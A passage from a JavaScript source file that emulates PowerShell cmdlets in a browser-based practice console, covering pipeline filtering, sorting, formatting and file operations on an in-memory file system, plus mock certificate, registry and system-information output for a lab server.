    return input.filter(function (o) { return truthy(self.evalBin({ t: 'bin', op: opName, l: { t: 'lit', v: getProp(o, prop) }, r: { t: 'lit', v: val } })); });
  });
  def('ForEach-Object', 'Runs a script block once for each item in the pipeline.', function (b, input) {
    needInput(input, 'ForEach-Object');
    var self = this, sb = b.get('Process', 0), out = [];
    if (sb && sb.__type === 'ScriptBlock') { input.forEach(function (o) { out = out.concat(self.runBlockWith(sb, o)); }); return out; }
    if (b.pos[0]) { var pn = toStr(this.evalExpr(b.pos[0])); return input.map(function (o) { return getProp(o, pn); }); }
    if (b.has('MemberName')) { var mn = toStr(b.get('MemberName')); return input.map(function (o) { return getProp(o, mn); }); }
    throw new PSError('ForEach-Object needs a script block, like ForEach-Object { $_.Name }.');
  });
  def('Select-Object', 'Selects objects or object properties.', function (b, input) {
    needInput(input, 'Select-Object');
    var items = input.slice();
    if (b.sw('Unique')) { var seen = {}; items = items.filter(function (x) { var k = toStr(x).toLowerCase(); if (seen[k]) return false; seen[k] = 1; return true; }); }
    if (b.has('Skip')) items = items.slice(Number(b.get('Skip')));
    if (b.has('First')) items = items.slice(0, Number(b.get('First')));
    if (b.has('Last')) items = items.slice(Math.max(0, items.length - Number(b.get('Last'))));
    if (b.has('Index')) { var idx = toArr(b.get('Index')); items = idx.map(function (i) { return items[i]; }).filter(function (x) { return x !== undefined; }); }
    if (b.has('ExpandProperty')) { var ep = toStr(b.get('ExpandProperty')); return flat(items.map(function (o) { var v = getProp(o, ep); if (v === null && !(o && typeof o === 'object')) throw new PSError("Property \"" + ep + "\" cannot be found."); return v; })); }
    var props = selectProps(this, b, 0);
    if (!props) return items;
    props = expandStar(props, items);
    var self = this;
    return items.map(function (o) {
      var n = { __type: 'Selected', __selected: [] };
      props.forEach(function (p) {
        var label = typeof p === 'object' ? p.label : p;
        var v = typeof p === 'object' ? p.get(o) : getProp(o, p);
        if (typeof p !== 'object') { if (isObj(o)) { var real = propKeys(o).filter(function (k) { return k.toLowerCase() === p.toLowerCase(); })[0]; if (real) label = real; } }
        n[label] = v; n.__selected.push(label);
      });
      return n;
    });
  });
  def('Sort-Object', 'Sorts objects by property values.', function (b, input) {
    needInput(input, 'Sort-Object');
    var props = selectProps(this, b, 0), desc = b.sw('Descending'), items = input.slice();
    var keyFns = props ? props.map(function (p) { return typeof p === 'object' ? p.get : function (o) { return getProp(o, p); }; }) : [function (o) { return o; }];
    var rawProps = props ? toArr(b.get('Property', 0)) : [], keyDesc = keyFns.map(function (f, i) {
      var rp = rawProps[i]; if (rp && rp.__hash) { if (rp.__data['descending'] !== undefined) return truthy(rp.__data['descending']); if (rp.__data['ascending'] !== undefined) return !truthy(rp.__data['ascending']); }
      return desc;
    });
    items.sort(function (x, y) {
      for (var i = 0; i < keyFns.length; i++) {
        var a = keyFns[i](x), c = keyFns[i](y);
        if (typeof a === 'boolean') a = a ? 1 : 0; if (typeof c === 'boolean') c = c ? 1 : 0;
        var r = (a === null || a === undefined) ? ((c === null || c === undefined) ? 0 : -1) : (c === null || c === undefined) ? 1 : cmpVals(a, c);
        if (r !== 0) return keyDesc[i] ? -r : r;
      }
      return 0;
    });
    if (b.sw('Unique')) { var seen = {}; items = items.filter(function (x) { var k = toStr(keyFns[0](x)).toLowerCase(); if (seen[k]) return false; seen[k] = 1; return true; }); }
    return items;
  });
  def('Measure-Object', 'Counts objects, or adds up numeric property values.', function (b, input) {
    input = input || [];
    var prop = b.get('Property', 0);
    var res = { __type: 'MeasureInfo', Count: 0, Average: null, Sum: null, Maximum: null, Minimum: null, Property: prop ? toStr(prop) : null };
    var vals = prop ? input.map(function (o) { return getProp(o, toStr(prop)); }).filter(function (v) { return v !== null && v !== undefined; }) : input;
    res.Count = vals.length;
    var nums = vals.map(Number).filter(function (n) { return !isNaN(n); });
    if (b.sw('Sum')) res.Sum = nums.reduce(function (a, c) { return a + c; }, 0);
    if (b.sw('Average')) res.Average = nums.length ? nums.reduce(function (a, c) { return a + c; }, 0) / nums.length : null;
    if (b.sw('Maximum')) res.Maximum = nums.length ? Math.max.apply(null, nums) : null;
    if (b.sw('Minimum')) res.Minimum = nums.length ? Math.min.apply(null, nums) : null;
    return res;
  });
  def('Group-Object', 'Groups objects that have the same value for a property.', function (b, input) {
    needInput(input, 'Group-Object');
    var propV = b.get('Property', 0), prop = toStr(propV), groups = {}, order = [];
    input.forEach(function (o) { var k = propV === undefined || (!isObj(o) && !isArr(o)) && propV === undefined ? toStr(o) : (propV && propV.__type === 'ScriptBlock' ? toStr(unwrap(this.runBlockWith(propV, o))) : (isArr(propV) ? propV.map(function (pp) { return pp && pp.__type === 'ScriptBlock' ? toStr(unwrap(this.runBlockWith(pp, o))) : toStr(getProp(o, toStr(pp))); }, this).join(', ') : toStr(getProp(o, prop)))); if (!groups[k.toLowerCase()]) { groups[k.toLowerCase()] = { __type: 'GroupInfo', Count: 0, Name: k, Group: [] }; order.push(k.toLowerCase()); } groups[k.toLowerCase()].Count++; groups[k.toLowerCase()].Group.push(o); }, this);
    if (b.sw('NoElement')) return order.map(function (k) { return { __type: 'GroupInfoNoElement', Count: groups[k].Count, Name: groups[k].Name, __selected: ['Count', 'Name'] }; });
    return order.map(function (k) { return groups[k]; });
  });
  def('Format-Table', 'Formats the output as a table.', function (b, input) {
    needInput(input, 'Format-Table');
    var props = selectProps(this, b, 0);
    var items = input.filter(function (x) { return x !== null && x !== undefined; });
    if (!items.length) return [];
    if (!isObj(items[0])) return { __formatted: true, lines: items.map(toStr) };
    props = props ? expandStar(props, items) : propsFor(items[0]);
    return { __formatted: true, lines: [''].concat(renderTable(items, props, { autosize: b.sw('AutoSize') })).concat(['']) };
  });
  def('Format-List', 'Formats the output as a list of properties, one per line.', function (b, input) {
    needInput(input, 'Format-List');
    var props = selectProps(this, b, 0), items = input.filter(function (x) { return x !== null && x !== undefined; });
    if (!items.length) return [];
    if (!isObj(items[0])) return { __formatted: true, lines: items.map(toStr) };
    var lines = [];
    items.forEach(function (o) {
      var ps = props ? expandStar(props, [o]) : (o.__type === 'Service' ? ['Name', 'DisplayName', 'Status', 'ServiceType', 'StartType'] : (o.__type === 'Cert' ? ['Subject', 'Issuer', 'Thumbprint', 'FriendlyName', 'NotBefore', 'NotAfter'] : propsFor(o)));
      lines = lines.concat(renderList([o], ps).slice(0, -1));
    });
    lines.push('');
    return { __formatted: true, lines: lines };
  });

  def('Get-Member', 'Gets the properties and methods of objects.', function (b, input) {
    needInput(input, 'Get-Member');
    var mt = b.has('MemberType') ? toStr(b.get('MemberType')).toLowerCase() : null, out = [], seen = {}, self = this;
    flat(input).forEach(function (o) {
      var tn = typeName(o); if (seen[tn]) return; seen[tn] = 1;
      var members = memberList(o);
      if (mt) members = members.filter(function (m) { return m.MemberType.toLowerCase().indexOf(mt) >= 0 || (mt === 'property' && /property$/i.test(m.MemberType)); });
      out.push({ __formatted: true, lines: ['', '   TypeName: ' + tn, ''].concat(renderTable(members.map(function (m) { m.__type = 'Member'; return m; }), ['Name', 'MemberType', 'Definition'])).concat(['']) });
    });
    return out;
  });
  function memberList(o) {
    var ms = [];
    function P(name, type, def, mtype) { ms.push({ Name: name, MemberType: mtype || 'Property', Definition: type + ' ' + name + ' ' + (def || '{get;}') }); }
    function M(name, def) { ms.push({ Name: name, MemberType: 'Method', Definition: def }); }
    if (typeof o === 'string') { M('Contains', 'bool Contains(string value)'); M('EndsWith', 'bool EndsWith(string value)'); M('IndexOf', 'int IndexOf(string value)'); M('Replace', 'string Replace(string oldValue, string newValue)'); M('Split', 'string[] Split(char[] separator)'); M('StartsWith', 'bool StartsWith(string value)'); M('Substring', 'string Substring(int startIndex, int length)'); M('ToLower', 'string ToLower()'); M('ToUpper', 'string ToUpper()'); M('Trim', 'string Trim()'); P('Length', 'int'); return ms; }
    if (typeof o === 'number') { M('CompareTo', 'int CompareTo(int value)'); M('Equals', 'bool Equals(int obj)'); M('GetType', 'type GetType()'); M('ToString', 'string ToString(string format)'); return ms; }
    if (isDate(o)) { ['AddDays', 'AddHours', 'AddMinutes', 'AddMonths', 'AddSeconds', 'AddYears'].forEach(function (m) { M(m, 'datetime ' + m + '(double value)'); }); M('Subtract', 'timespan Subtract(datetime value)'); M('ToLongDateString', 'string ToLongDateString()'); M('ToShortDateString', 'string ToShortDateString()'); M('ToString', 'string ToString(string format)'); ['Date', 'Day', 'DayOfWeek', 'DayOfYear', 'Hour', 'Minute', 'Month', 'Second', 'Year'].forEach(function (p) { P(p, 'int'); }); return ms; }
    if (o && o.__type === 'Service') { ['Close', 'Continue', 'Pause', 'Refresh', 'Start', 'Stop', 'WaitForStatus'].forEach(function (m) { M(m, 'void ' + m + '()'); }); P('Name', 'string', '{get;set;}', 'AliasProperty'); P('CanStop', 'bool'); P('DisplayName', 'string', '{get;set;}'); P('MachineName', 'string', '{get;set;}'); P('ServiceName', 'string', '{get;set;}'); P('StartType', 'System.ServiceProcess.ServiceStartMode'); P('Status', 'System.ServiceProcess.ServiceControllerStatus'); return ms; }
    if (o && o.__type === 'Process') { ['Kill', 'Refresh', 'WaitForExit'].forEach(function (m) { M(m, 'void ' + m + '()'); }); P('Name', 'string', '', 'AliasProperty'); P('CPU', 'double', '{get=$this.TotalProcessorTime.TotalSeconds;}', 'ScriptProperty'); P('Handles', 'int'); P('Id', 'int'); P('ProcessName', 'string'); P('StartTime', 'datetime'); P('WorkingSet', 'long'); return ms; }
    if (o && o.__type === 'Cert') { ['Verify', 'GetNameInfo', 'Export'].forEach(function (m) { M(m, 'bool ' + m + '()'); }); P('FriendlyName', 'string', '{get;set;}'); P('HasPrivateKey', 'bool'); P('Issuer', 'string'); P('NotAfter', 'datetime'); P('NotBefore', 'datetime'); P('SerialNumber', 'string'); P('Subject', 'string'); P('Thumbprint', 'string'); return ms; }
    if (o && (o.__type === 'FileInfo' || o.__type === 'DirectoryInfo')) { ['CopyTo', 'Delete', 'MoveTo', 'Refresh'].forEach(function (m) { M(m, 'void ' + m + '()'); }); propKeys(o).forEach(function (k) { P(k, isDate(o[k]) ? 'datetime' : typeof o[k] === 'number' ? 'long' : typeof o[k] === 'boolean' ? 'bool' : 'string'); }); return ms; }
    if (o && o.__hash) { M('Add', 'void Add(Object key, Object value)'); M('ContainsKey', 'bool ContainsKey(Object key)'); M('Remove', 'void Remove(Object key)'); P('Count', 'int'); P('Keys', 'ICollection'); P('Values', 'ICollection'); return ms; }
    if (isObj(o)) { M('Equals', 'bool Equals(System.Object obj)'); M('GetType', 'type GetType()'); M('ToString', 'string ToString()'); propKeys(o).forEach(function (k) { P(k, typeName(o[k]).replace(/^System\./, '').toLowerCase(), k + '=' + cellStr(o[k]), 'NoteProperty'); ms[ms.length - 1].Definition = typeName(o[k]).replace(/^System\./, '').toLowerCase() + ' ' + k + '=' + cellStr(o[k]); }); return ms; }
    return ms;
  }

  // ---- files ----
  function provider(path) { var m = /^(cert|env|hklm|hkcu):/i.exec(toStr(path)); return m ? m[1].toLowerCase() : 'fs'; }
  def('Get-ChildItem', 'Gets the items in a folder, or in another location like the registry or certificate store.', function (b) {
    var paths = b.get('Path', 0); if (paths === undefined) paths = b.get('LiteralPath'); if (paths === undefined) paths = this.cwd;
    var filter = b.get('Filter'), self = this, out = [];
    toArr(paths).forEach(function (p) {
      var prov = provider(p);
      if (prov === 'cert') {
        var cp = toStr(p).replace(/\\$/, '').toLowerCase();
        if (/^cert:$/i.test(cp) || /^cert:\\$/i.test(toStr(p))) { out.push({ __type: 'PSCustomObject', Location: 'CurrentUser', StoreNames: '{My, Root, CA...}' }, { __type: 'PSCustomObject', Location: 'LocalMachine', StoreNames: '{My, Root, CA, WebHosting...}' }); return; }
        if (/^cert:\\localmachine\\my$/.test(cp)) {
          var cs = self.certs.slice();
          if (b.has('ExpiringInDays')) { var lim = new Date(); lim.setDate(lim.getDate() + Number(b.get('ExpiringInDays'))); cs = cs.filter(function (c) { return c.NotAfter <= lim && c.NotAfter >= new Date(); }); }
          out = out.concat(cs); return;
        }
        if (/^cert:\\currentuser\\my$/.test(cp)) { out = out.concat(self.userCerts || []); return; }
        if (/^cert:\\(localmachine|currentuser)$/.test(cp)) { ['My', 'Root', 'CA', 'WebHosting', 'TrustedPublisher'].forEach(function (s) { out.push({ __type: 'PSCustomObject', Name: s }); }); return; }
        if (/^cert:\\(currentuser\\my|localmachine\\root|localmachine\\ca|localmachine\\webhosting)$/.test(cp)) return;
        self.nonTerm("Get-ChildItem : Cannot find path '" + p + "' because it does not exist."); return;
      }
      if (prov === 'env') {
        Object.keys(self.vars).filter(function (k) { return k.indexOf('env:') === 0; }).sort().forEach(function (k) { out.push({ __type: 'EnvVar', Name: k.substr(4).toUpperCase(), Value: self.vars[k] }); }); return;
      }
      if (prov === 'hklm' || prov === 'hkcu') { out.push({ __type: 'PSCustomObject', Name: toStr(p) + '\\(subkeys not shown in the practice console)' }); return; }
      var full = self.resolvePath(p);
      var start;
      if (/[*?]/.test(full)) { start = self.globNodes(full); if (!start.length) { return; } }
      else { var nd = self.fs[full.toLowerCase()]; if (!nd) { self.nonTerm("Get-ChildItem : Cannot find path '" + full + "' because it does not exist.", ctxFor(b)); return; } start = nd.type === 'dir' ? self.children(full) : [nd]; }
      var collect = function (list) {
        list.forEach(function (n) {
          out.push(n);
          if (b.sw('Recurse') && n.type === 'dir') collect(self.children(n.path));
        });
      };
      collect(start);
    });
    var items = out.map(function (n) { return n.type ? self.itemObj(n) : n; });
    if (filter !== undefined) { var re = wildToRe(filter); items = items.filter(function (o) { return o.__type === 'Cert' || o.__type === 'EnvVar' ? true : re.test(o.Name); }); }
    if (b.has('Include')) { var inc = toArr(b.get('Include')).map(wildToRe); items = items.filter(function (o) { return inc.some(function (r) { return r.test(o.Name); }); }); }
    if (b.sw('File')) items = items.filter(function (o) { return o.__type === 'FileInfo'; });
    if (b.sw('Directory')) items = items.filter(function (o) { return o.__type === 'DirectoryInfo'; });
    return items;
  }, { paramAliases: { r: 'recurse', ad: 'directory', af: 'file' } });
  function ctxFor(b) { return { errorAction: b.has('ErrorAction') ? toStr(b.get('ErrorAction')) : undefined }; }

  def('Get-Item', 'Gets one item, such as a file or folder.', function (b) {
    var p = b.get('Path', 0), self = this, out = [];
    toArr(p).forEach(function (x) {
      if (provider(x) === 'env') {
        var en = toStr(x).split(':')[1].replace(/^\\/, ''), er = wildToRe(en || '*'), hit = false;
        Object.keys(self.vars).filter(function (k) { return k.indexOf('env:') === 0 && er.test(k.substr(4)); }).sort().forEach(function (k) { hit = true; out.push({ __type: 'EnvVar', Name: k.substr(4).toUpperCase(), Value: self.vars[k] }); });
        if (!hit) self.nonTerm("Get-Item : Cannot find path '" + en + "' because it does not exist.", ctxFor(b));
        return;
      }
      if (provider(x) === 'cert') { var tp = toStr(x).split('\\').pop().toUpperCase(); var c = self.certs.filter(function (cc) { return cc.Thumbprint === tp; }); if (c.length) out.push(c[0]); else self.nonTerm("Cannot find path '" + x + "' because it does not exist."); return; }
      var ns = self.globNodes(x); if (!ns.length) { self.nonTerm("Get-Item : Cannot find path '" + self.resolvePath(x) + "' because it does not exist.", ctxFor(b)); return; }
      ns.forEach(function (n) { out.push(self.itemObj(n)); });
    });
    return out;
  });
  def('Test-Path', 'Tells you whether a path exists: True or False.', function (b) {
    var p = b.get('Path', 0); if (p === undefined) throw new PSError('Test-Path needs a path.');
    var self = this;
    return toArr(p).map(function (x) {
      if (provider(x) === 'cert') return /^cert:\\(localmachine|currentuser)(\\my)?\\?$/i.test(toStr(x)) || self.certs.some(function (c) { return toStr(x).toUpperCase().indexOf(c.Thumbprint) >= 0; });
      if (provider(x) === 'env') return self.getVar('env:' + toStr(x).split(':')[1].replace(/^\\/, '')) !== null;
      var ns = self.globNodes(x);
      if (b.has('PathType')) { var pt = toStr(b.get('PathType')).toLowerCase(); return ns.some(function (n) { return pt === 'leaf' ? n.type === 'file' : pt === 'container' ? n.type === 'dir' : true; }); }
      return ns.length > 0;
    });
  });
  def('New-Item', 'Creates a new file or folder.', function (b) {
    var paths = toArr(b.get('Path', 0)), name = b.get('Name'), type = toStr(b.get('ItemType') || 'File').toLowerCase(), self = this, out = [];
    paths.forEach(function (p) {
      var full = self.resolvePath(name !== undefined ? toStr(p).replace(/\\$/, '') + '\\' + toStr(name) : p);
      if (b.sw('WhatIf')) { self.emitText('What if: Performing the operation "Create ' + (type === 'directory' ? 'Directory' : 'File') + '" on target "Destination: ' + full + '".'); return; }
      var ex = self.fs[full.toLowerCase()];
      if (type === 'directory' || type === 'folder') {
        if (ex && !b.sw('Force')) { self.nonTerm("New-Item : An item with the specified name " + full + " already exists.", ctxFor(b)); return; }
        // make parents
        var parts = full.split('\\'), acc = parts[0];
        for (var i = 1; i < parts.length; i++) { acc += '\\' + parts[i]; if (!self.fs[acc.toLowerCase()]) self.fs[acc.toLowerCase()] = { type: 'dir', path: acc, mtime: new Date(), ctime: new Date() }; }
        out.push(self.itemObj(self.fs[full.toLowerCase()]));
      } else {
        if (ex && !b.sw('Force')) { self.nonTerm("New-Item : The file '" + full + "' already exists.", ctxFor(b)); return; }
        var parent = self.parentOf(full);
        if (!self.fs[parent.toLowerCase()]) { if (b.sw('Force')) { self.runCommand({ name: 'New-Item', args: [{ name: 'Path', value: { t: 'str', v: parent } }, { name: 'ItemType', value: { t: 'str', v: 'Directory' } }, { name: 'Force', value: { t: 'bool', v: true } }] }, null); } else { self.nonTerm("New-Item : Could not find a part of the path '" + full + "'.", ctxFor(b)); return; } }
        self.writeFile(full, b.has('Value') ? toStr(b.get('Value')) : '', false);
        out.push(self.itemObj(self.fs[full.toLowerCase()]));
      }
    });
    return out;
  });
  def('mkdir', 'Creates a new folder (a shortcut for New-Item -ItemType Directory).', function (b) {
    return COMMANDS['new-item'].impl.call(this, new Bound([{ name: 'Path', value: b.node('Path', 0) }, { name: 'ItemType', value: { t: 'str', v: 'Directory' } }], this), null);
  });
  function inputPaths(session, b, input) {
    var p = b.get('Path', 0); if (p === undefined) p = b.get('LiteralPath');
    var list = [];
    if (p !== undefined) toArr(p).forEach(function (x) { list.push(toStr(x)); });
    (input || []).forEach(function (o) { if (o && o.FullName) list.push(o.FullName); else if (typeof o === 'string') list.push(o); });
    return list;
  }
  function copyNode(session, src, destFull, move) {
    var srcN = session.fs[src.path.toLowerCase()];
    var now = new Date();
    if (srcN.type === 'file') {
      session.fs[destFull.toLowerCase()] = { type: 'file', path: destFull, content: srcN.content, size: srcN.size, mtime: srcN.mtime, ctime: now };
    } else {
      session.fs[destFull.toLowerCase()] = { type: 'dir', path: destFull, mtime: srcN.mtime, ctime: now };
      session.children(srcN.path).forEach(function (c) { copyNode(session, c, destFull + '\\' + session.leafOf(c.path), move); });
    }
    if (move) delete session.fs[srcN.path.toLowerCase()];
  }
  function copyOrMove(move) {
    return function (b, input) {
      var self = this, sources = inputPaths(this, b, input), dest = b.get('Destination', 1);
      if (dest === undefined) throw new PSError((move ? 'Move-Item' : 'Copy-Item') + ' needs a -Destination.');
      var destFull = this.resolvePath(dest), destN = this.fs[destFull.toLowerCase()];
      sources.forEach(function (s) {
        var nodes = self.globNodes(s);
        if (!nodes.length) { self.nonTerm("Cannot find path '" + self.resolvePath(s) + "' because it does not exist.", ctxFor(b)); return; }
        nodes.forEach(function (n) {
          var target = (destN && destN.type === 'dir') ? destFull.replace(/\\$/, '') + '\\' + self.leafOf(n.path) : destFull;
          if (b.sw('WhatIf')) { self.emitText('What if: Performing the operation "' + (move ? 'Move' : 'Copy') + ' ' + (n.type === 'dir' ? 'Directory' : 'File') + '" on target "Item: ' + n.path + ' Destination: ' + target + '".'); return; }
          if (!self.fs[self.parentOf(target).toLowerCase()]) { self.nonTerm("Could not find a part of the path '" + target + "'.", ctxFor(b)); return; }
          if (self.fs[target.toLowerCase()] && self.fs[target.toLowerCase()].type === 'file' && move && !b.sw('Force')) { self.nonTerm('Cannot create a file when that file already exists.', ctxFor(b)); return; }
          if (n.type === 'dir' && !move && !b.sw('Recurse')) { self.fs[target.toLowerCase()] = { type: 'dir', path: target, mtime: new Date(), ctime: new Date() }; return; }
          copyNode(self, n, target, move);
          if (move && n.type === 'dir') { var pre = n.path.toLowerCase() + '\\'; Object.keys(self.fs).forEach(function (k) { if (k.indexOf(pre) === 0) delete self.fs[k]; }); }
        });
      });
      return [];
    };
  }
  def('Copy-Item', 'Copies a file or folder to another location.', copyOrMove(false));
  def('Move-Item', 'Moves a file or folder to another location.', copyOrMove(true));
  def('Rename-Item', 'Renames an item in place.', function (b, input) {
    var p = inputPaths(this, b, input)[0], nn = toStr(b.get('NewName', 1)), n = this.node(p);
    if (!n) { this.nonTerm("Rename-Item : Cannot rename because item at '" + p + "' does not exist.", ctxFor(b)); return []; }
    var target = this.parentOf(n.path) + '\\' + nn;
    if (b.sw('WhatIf')) { this.emitText('What if: Performing the operation "Rename File" on target "Item: ' + n.path + ' Destination: ' + target + '".'); return []; }
    copyNode(this, n, target, true); return [];
  });
  def('Remove-Item', 'Deletes files and folders.', function (b, input) {
    var self = this, paths = inputPaths(this, b, input);
    paths.forEach(function (p) {
      var nodes = self.globNodes(p);
      if (!nodes.length && !/[*?]/.test(p)) { self.nonTerm("Remove-Item : Cannot find path '" + self.resolvePath(p) + "' because it does not exist.", ctxFor(b)); return; }
      nodes.forEach(function (n) {
        if (b.sw('WhatIf')) { self.emitText('What if: Performing the operation "Remove ' + (n.type === 'dir' ? 'Directory' : 'File') + '" on target "' + n.path + '".'); return; }
        if (n.type === 'dir' && self.children(n.path).length && !b.sw('Recurse')) { self.nonTerm('Remove-Item : The item at ' + n.path + ' has children and the Recurse parameter was not specified. (Real PowerShell would ask you to confirm here.)', ctxFor(b)); return; }
        var pre = n.path.toLowerCase() + '\\';
        Object.keys(self.fs).forEach(function (k) { if (k === n.path.toLowerCase() || k.indexOf(pre) === 0) delete self.fs[k]; });
      });
    });
    return [];
  });
  def('Get-Content', 'Gets the contents of a file, one line at a time.', function (b) {
    var self = this, out = [];
    toArr(b.get('Path', 0)).forEach(function (p) {
      var ns = self.globNodes(p);
      if (!ns.length) { self.nonTerm("Get-Content : Cannot find path '" + self.resolvePath(p) + "' because it does not exist.", ctxFor(b)); return; }
      ns.forEach(function (n) { if (n.type === 'dir') { self.nonTerm("Get-Content : Unable to get content because it is a directory: '" + n.path + "'."); return; } var lines = n.content.replace(/\r\n/g, '\n').split('\n'); if (lines.length && lines[lines.length - 1] === '') lines.pop(); out = out.concat(b.sw('Raw') ? [n.content] : lines); });
    });
    if (b.has('TotalCount') || b.has('First')) out = out.slice(0, Number(b.get('TotalCount') || b.get('First')));
    if (b.has('Tail') || b.has('Last')) out = out.slice(-Number(b.get('Tail') || b.get('Last')));
    return out;
  });
  function writeCmd(append, asText) {
    return function (b, input) {
      var path = b.get('FilePath', 0); if (path === undefined) path = b.get('Path', 0);
      if (path === undefined) throw new PSError('Give a file path to write to.');
      var vals = input || []; if (b.has('Value')) vals = toArr(b.get('Value')); else if (!input && b.pos.length > 1) vals = toArr(b.get('', 1)); if (b.has('InputObject')) vals = toArr(b.get('InputObject'));
      // Set-Content and Add-Content write each object's own text (its ToString()); Out-File writes what the screen would show.
      var text = (asText ? flat(vals).map(function (v) { return toStr(v); }) : formatValues(this, vals).map(function (l) { return l.text; })).join('\r\n');
      if (b.sw('WhatIf')) { this.emitText('What if: Performing the operation "Write" on target "' + this.resolvePath(path) + '".'); return []; }
      this.writeFile(path, text + (text ? '\r\n' : ''), append || b.sw('Append'));
      return [];
    };
  }
  def('Out-File', 'Sends output to a file.', writeCmd(false));
  def('Set-Content', 'Writes new content to a file, replacing what was there.', writeCmd(false, true));
  def('Add-Content', 'Adds content to the end of a file.', writeCmd(true, true));
  def('Get-FileHash', "Calculates a file's hash, so you can check two files are identical.", function (b, input) {
    var self = this, out = [], paths = inputPaths(this, b, input), alg = toStr(b.get('Algorithm') || 'SHA256').toUpperCase();
    paths.forEach(function (p) {
      self.globNodes(p).forEach(function (n) { if (n.type !== 'file') return; out.push({ __type: 'FileHash', Algorithm: alg, Hash: fakeHash(n.content + '|' + (n.size || 0), alg === 'MD5' ? 32 : alg === 'SHA1' ? 40 : 64), Path: n.path }); });
    });
    return out;
  });
  function fakeHash(s, len) {
    // A simple, repeatable stand-in for a real hash (the practice console doesn't do real cryptography).
    var h1 = 0x811c9dc5, out = '';
    for (var round = 0; out.length < len; round++) {
      for (var i = 0; i < s.length; i++) { h1 ^= s.charCodeAt(i) + round; h1 = Math.imul(h1, 16777619) >>> 0; }
      h1 ^= round * 2654435761; h1 = Math.imul(h1, 16777619) >>> 0;
      out += ('00000000' + h1.toString(16)).slice(-8);
    }
    return out.substr(0, len).toUpperCase();
  }
  def('Set-Location', 'Changes the current folder.', function (b) {
    var p = b.get('Path', 0); if (p === undefined) p = this.home;
    if (provider(p) !== 'fs') { this.cwd = toStr(p); return []; }
    var n = this.node(p);
    if (!n || n.type !== 'dir') { this.nonTerm("Set-Location : Cannot find path '" + this.resolvePath(p) + "' because it does not exist."); return []; }
    this.cwd = n.path; return [];
  });
  def('Get-Location', 'Shows the current folder.', function () { return { __type: 'PSCustomObject', Path: this.cwd }; });
  def('Join-Path', 'Joins a folder path and a child path with exactly one backslash.', function (b) {
    var p = toStr(b.get('Path', 0)), c = toStr(b.get('ChildPath', 1));
    return p.replace(/\\+$/, '') + '\\' + c.replace(/^\\+/, '');
  });
  def('Split-Path', 'Returns part of a path: the folder or the file name.', function (b) {
    var p = toStr(b.get('Path', 0)).replace(/\\$/, '');
    if (b.sw('Leaf')) return p.substr(p.lastIndexOf('\\') + 1);
    return p.lastIndexOf('\\') > 2 ? p.substr(0, p.lastIndexOf('\\')) : p.substr(0, 3);
  });
  def('Get-PSDrive', 'Gets the drives you can use.', function () {
    return [['Alias', '', '', 'Alias', ''], ['C', 58.21, 41.69, 'FileSystem', 'C:\\'], ['Cert', '', '', 'Certificate', '\\'], ['Env', '', '', 'Environment', ''],
      ['Function', '', '', 'Function', ''], ['HKCU', '', '', 'Registry', 'HKEY_CURRENT_USER'], ['HKLM', '', '', 'Registry', 'HKEY_LOCAL_MACHINE'], ['Variable', '', '', 'Variable', ''], ['WSMan', '', '', 'WSMan', '']]
      .map(function (d) { return { __type: 'PSDrive', Name: d[0], 'Used (GB)': d[1], 'Free (GB)': d[2], Provider: d[3], Root: d[4] }; });
  });
  def('Get-PSProvider', 'Gets the kinds of data PowerShell can browse like drives.', function () {
    return [['Registry', 'ShouldProcess, Transactions', '{HKLM, HKCU}'], ['Alias', 'ShouldProcess', '{Alias}'], ['Environment', 'ShouldProcess', '{Env}'],
      ['FileSystem', 'Filter, ShouldProcess, Credentials', '{C}'], ['Function', 'ShouldProcess', '{Function}'], ['Variable', 'ShouldProcess', '{Variable}'],
      ['Certificate', 'ShouldProcess', '{Cert}'], ['WSMan', 'Credentials', '{WSMan}']].map(function (p) { return { __type: 'PSCustomObject', Name: p[0], Capabilities: p[1], Drives: p[2] }; });
  });
  def('Get-ItemProperty', 'Reads properties of an item, such as registry values.', function (b) {
    var p = toStr(b.get('Path', 0)), names = b.get('Name', 1);
    if (p === '.' || p === '') p = this.cwd;
    if (/currentversion/i.test(p)) {
      var all = { ProductName: 'Windows Server 2022 Standard', CurrentBuild: '20348', DisplayVersion: '21H2', EditionID: 'ServerStandard', InstallationType: 'Server', CurrentMajorVersionNumber: 10, CurrentMinorVersionNumber: 0, RegisteredOwner: 'Lab Admin' };
      var o = { __type: 'PSCustomObject' };
      (names !== undefined ? toArr(names) : Object.keys(all)).forEach(function (n) { var k = Object.keys(all).filter(function (x) { return x.toLowerCase() === toStr(n).toLowerCase(); })[0]; if (k) o[k] = all[k]; });
      o.PSPath = 'Microsoft.PowerShell.Core\\Registry::HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion';
      return o;
    }
    var n = this.node(p); if (n) return this.itemObj(n);
    throw new PSError('The practice console only knows the registry key HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion. Try other keys on your lab machine.', 'unsupported');
  });

  // ---- system info ----
  def('Get-CimInstance', 'Reads management information, such as operating system or disk details.', function (b) {
    var cls = toStr(b.get('ClassName', 0) || b.get('Class')).toLowerCase();
    var boot = new Date(); boot.setDate(boot.getDate() - 4); boot.setHours(6, 12, 30, 0);
    if (cls === 'win32_operatingsystem') return { __type: 'OS', SystemDirectory: 'C:\\Windows\\system32', Organization: '', BuildNumber: '20348', RegisteredUser: 'Lab Admin', SerialNumber: '00454-60000-00001-AA000', Version: '10.0.20348', Caption: 'Microsoft Windows Server 2022 Standard', LastBootUpTime: boot, TotalVisibleMemorySize: 8388148, FreePhysicalMemory: 3912004, CSName: COMPUTER, OSArchitecture: '64-bit' };
    if (cls === 'win32_logicaldisk') return { __type: 'Disk', DeviceID: 'C:', DriveType: 3, ProviderName: '', VolumeName: '', Size: 106847793152, FreeSpace: 44766584832 };
    if (cls === 'win32_computersystem') return { __type: 'PSCustomObject', Name: COMPUTER, Domain: 'lab.local', Manufacturer: 'Microsoft Corporation', Model: 'Virtual Machine', TotalPhysicalMemory: 8589463552, NumberOfProcessors: 1, NumberOfLogicalProcessors: 2 };
    if (cls === 'win32_bios') return { __type: 'PSCustomObject', SMBIOSBIOSVersion: 'Hyper-V UEFI Release v4.1', Manufacturer: 'Microsoft Corporation', SerialNumber: '0000-0000-0000-0000' };
    throw new PSError('The practice console knows Win32_OperatingSystem, Win32_LogicalDisk, Win32_ComputerSystem and Win32_BIOS. Try ' + cls + ' on your lab machine.', 'unsupported');
  });
  def('Get-ExecutionPolicy', 'Shows the execution policy.', function (b) {
